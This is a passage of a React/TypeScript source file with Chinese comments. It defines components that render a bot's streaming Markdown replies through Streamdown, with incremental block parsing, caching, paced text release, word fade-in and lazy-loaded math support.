    content.length < INCREMENTAL_PARAGRAPH_MIN_CONTENT
  ) {
    return (
      <Block
        {...props}
        index={index}
        rehypePlugins={withMdCache(plugins, false)}
      />
    );
  }
  const split = splitIncrementalParagraph(content, state.chunks);
  const inlineComponents = inlineComponentsFor(components);
  const nodes: ReactNode[] = [];
  for (let i = 0; i < split.chunks.length; i += 1) {
    nodes.push(
      <Block
        {...rest}
        components={inlineComponents}
        content={split.chunks[i] ?? ""}
        index={i}
        isIncomplete={false}
        key={`chunk-${i}`}
        rehypePlugins={withMdCache(plugins, true)}
      />,
    );
    const separator = split.separators[i];
    if (separator) nodes.push(separator);
  }
  if (split.tail.length > 0) {
    nodes.push(
      <Block
        {...rest}
        components={inlineComponents}
        content={split.tail}
        index={split.chunks.length}
        isIncomplete={isIncomplete}
        key={`chunk-${split.chunks.length}`}
        rehypePlugins={withMdCache(plugins, false)}
      />,
    );
  }
  const Paragraph = (components as Record<string, unknown> | undefined)?.p ?? "p";
  if (typeof Paragraph === "string") {
    return <p>{nodes}</p>;
  }
  const ParagraphComponent = Paragraph as ComponentType<{
    children?: ReactNode;
  }>;
  return <ParagraphComponent>{nodes}</ParagraphComponent>;
}

/**
 * Streamdown 的块组件换成带解析缓存的版本（md-cache.ts）：渲染仍交给 Streamdown 自己的 `Block`，
 * 只是在它的 rehype 插件列表末尾挂上缓存。正在流式变长的末块只查不存；词级淡入插件仅作用于未封口末块。
 */
export function CachedBlock(props: BlockProps) {
  const tail = useContext(MdTailContext);
  const wordFade = useContext(WordFadeTailContext);
  // 有动画插件时每块的 hast 带着时间线状态，不能复用。
  if (props.animatePlugin) return <Block {...props} />;
  const isTailBlock = props.index === (tail?.count ?? 0) - 1;
  const growingTail = !!tail?.live && isTailBlock;
  const applyWordFade = !!wordFade?.active && isTailBlock;
  const plugins = applyWordFade
    ? withWordFade(props.rehypePlugins)
    : props.rehypePlugins;
  if (growingTail && props.rehypePlugins && plugins) {
    return (
      <IncrementalParagraphBlock
        plugins={plugins as NonNullable<BlockProps["rehypePlugins"]>}
        props={props}
      />
    );
  }
  return (
    <Block
      {...props}
      rehypePlugins={withMdCache(
        plugins,
        !growingTail && !applyWordFade && !tail?.mathPending,
      )}
    />
  );
}

/**
 * Bot 的 Markdown 回复，流式时按帧匀速放字（use-smooth-text.ts），不再一批一批地蹦。
 *
 * Streamdown 本身就是给流式写的（未闭合的 ** / ``` 先补上），这里结合流尾未闭合稳定化缓冲与匀速放字，
 * 避免半截围栏头部、半截 GFM 表头分隔行或未闭合 `\[...` 公式闪烁。
 * 历史消息挂载时整段显示；只有挂载之后继续变长或显式 `streaming={true}` 的内容才处于流式态。
 */
export const SmoothStreamdown = memo(function SmoothStreamdown({
  children,
  streaming,
  plugins,
  components,
  remarkPlugins,
  rehypePlugins,
  className,
  ...props
}: Omit<ComponentProps<typeof Streamdown>, "children"> & {
  children: string;
  streaming?: boolean;
}) {
  const shown = useSmoothText(children ?? "", streaming !== false);
  const bot = useDeclaredBotId();
  const origin =
    typeof window === "undefined" ? "" : (window.location?.origin ?? "");
  // 挂载后内容变过或显式 streaming=true 就算「流式中」：此后末块不入缓存。
  const first = useRef(children);
  const tail = useRef<MdTail | null>(null);
  if (!tail.current) tail.current = { live: false, count: 0 };
  if (streaming === false) tail.current.live = false;
  else if (streaming === true || children !== first.current)
    tail.current.live = true;
  const isLive = tail.current.live;
  const wordFading = useWordFading(isLive);
  const incStabilizerRef = useRef<ReturnType<
    typeof createIncrementalStabilizer
  > | null>(null);
  const stabilized = useMemo(() => {
    if (!isLive) {
      incStabilizerRef.current?.reset();
      return stabilizeStreamingMarkdown(shown, false);
    }
    if (!incStabilizerRef.current) {
      incStabilizerRef.current = createIncrementalStabilizer();
    }
    return incStabilizerRef.current(shown, true);
  }, [shown, isLive]);
  const incPreprocessRef = useRef<ReturnType<
    typeof createIncrementalMarkdownPreprocess
  > | null>(null);
  const processedResult = useMemo(() => {
    const beforeStableLen = incPreprocessRef.current?.stableOutLength() ?? 0;
    if (!isLive) {
      incPreprocessRef.current?.reset();
      return {
        text: preprocessMarkdownText(stabilized, bot, origin),
        scanFrom: 0,
      };
    }
    if (!incPreprocessRef.current) {
      incPreprocessRef.current = createIncrementalMarkdownPreprocess();
    }
    const text = incPreprocessRef.current(stabilized, bot, origin, true);
    const afterStableLen = incPreprocessRef.current.stableOutLength();
    const scanFrom = Math.min(beforeStableLen, afterStableLen);
    return { text, scanFrom };
  }, [stabilized, bot, origin, isLive]);
  const processed = processedResult.text;
  const callerMath = plugins?.math;
  const hadMathRef = useRef(false);
  const prevProcessedRef = useRef("");
  const needsMath = useMemo(() => {
    if (callerMath) {
      hadMathRef.current = false;
      prevProcessedRef.current = processed;
      return false;
    }
    const prev = prevProcessedRef.current;
    const isExtension = prev.length > 0 && processed.startsWith(prev);
    if (processed === prev) {
      return hadMathRef.current;
    }
    let next = hadMathRef.current;
    if (!isLive || !isExtension) {
      next = containsMathSyntax(processed);
    } else if (!hadMathRef.current) {
      const scanFrom = processedResult.scanFrom;
      const tailSlice =
        scanFrom > 0 && scanFrom <= processed.length
          ? processed.slice(scanFrom)
          : processed;
      next = containsMathSyntax(tailSlice);
    }
    hadMathRef.current = next;
    prevProcessedRef.current = processed;
    return next;
  }, [callerMath, processed, processedResult.scanFrom, isLive]);
  const dynamicMathPlugin = useSyncExternalStore(
    needsMath ? subscribeMathPlugin : subscribeNoop,
    needsMath ? getMathPluginSnapshot : getNullMathPlugin,
    getMathPluginServerSnapshot,
  );
  const mathPending = needsMath && !dynamicMathPlugin;
  tail.current.mathPending = mathPending;
  useExternalConnection(mathPending, () => {
    requestMathPlugin();
  });
  const activeMath = callerMath ?? (needsMath ? dynamicMathPlugin : undefined);
  const mergedPlugins = useMemo(() => {
    if (!plugins) {
      return activeMath && defaultMathPlugins && activeMath === loadedMathPlugin
        ? defaultMathPlugins
        : activeMath
          ? { math: activeMath }
          : NO_MATH_PLUGINS;
    }
    if (plugins.math || !activeMath) return plugins;
    return { ...plugins, math: activeMath };
  }, [plugins, activeMath]);
  const mergedRemarkPlugins = useMemo(
    () =>
      remarkPlugins
        ? [
            ...remarkPlugins,
            remarkCjkAutolinks as unknown as NonNullable<
              ComponentProps<typeof Streamdown>["remarkPlugins"]
            >[number],
          ]
        : DEFAULT_REMARK_PLUGINS,
    [remarkPlugins],
  );
  const mergedRehypePlugins = useMemo(
    () =>
      rehypePlugins
        ? [...SAFE_MARKDOWN_REHYPE_PLUGINS, ...rehypePlugins]
        : SAFE_MARKDOWN_REHYPE_PLUGINS,
    [rehypePlugins],
  );
  const mergedComponents = useMemo(() => {
    const callerSpan = components?.span;
    const spanRenderer = ({
      className: spanClassName,
      children: spanChildren,
      node: spanNode,
      ...spanRest
    }: ComponentProps<"span"> & { node?: unknown }) => {
      if (
        typeof spanClassName === "string" &&
        spanClassName.split(/\s+/).includes("katex-display")
      ) {
        return (
          <DisplayMath className={spanClassName} {...spanRest}>
            {spanChildren}
          </DisplayMath>
        );
      }
      if (typeof callerSpan === "function") {
        const CallerSpan = callerSpan as (
          p: ComponentProps<"span"> & { node?: unknown },
        ) => ReactNode;
        return (
          <CallerSpan className={spanClassName} node={spanNode} {...spanRest}>
            {spanChildren}
          </CallerSpan>
        );
      }
      return (
        <span className={spanClassName} {...spanRest}>
          {spanChildren}
        </span>
      );
    };
    return {
      ...components,
      code: components?.code ?? MarkdownCodeWithBridge,
      span: spanRenderer,
    } as ComponentProps<typeof Streamdown>["components"];
  }, [components]);
  const incRef = useRef<ReturnType<typeof createIncrementalBlockParser> | null>(
    null,
  );
  if (!incRef.current)
    incRef.current = createIncrementalBlockParser(parseMarkdownIntoBlocks);
  const split = useRef((markdown: string) => {
    const blocks =
      tail.current?.live && incRef.current
        ? incRef.current(markdown)
        : mergeDisplayMathBlocks(parseMarkdownIntoBlocks(markdown), markdown);
    if (tail.current) tail.current.count = blocks.length;
    return blocks;
  }).current;
  const wordFadeCtx = useMemo(() => ({ active: wordFading }), [wordFading]);
  const mergedClassName = useMemo(() => {
    if (!wordFading) return className;
    return className ? `${className} word-fading` : "word-fading";
  }, [className, wordFading]);
  return (
    <MdTailContext value={tail.current}>
      <WordFadeTailContext value={wordFadeCtx}>
        <Streamdown
          className={mergedClassName}
          data-streaming={isLive ? "true" : undefined}
          translations={STREAMDOWN_ZH}
          BlockComponent={CachedBlock}
          components={mergedComponents}
          parseMarkdownIntoBlocksFn={split}
          plugins={mergedPlugins}
          remarkPlugins={mergedRemarkPlugins}
          rehypePlugins={mergedRehypePlugins}
          {...props}
        >
          {processed}
        </Streamdown>
      </WordFadeTailContext>
    </MdTailContext>
  );
});
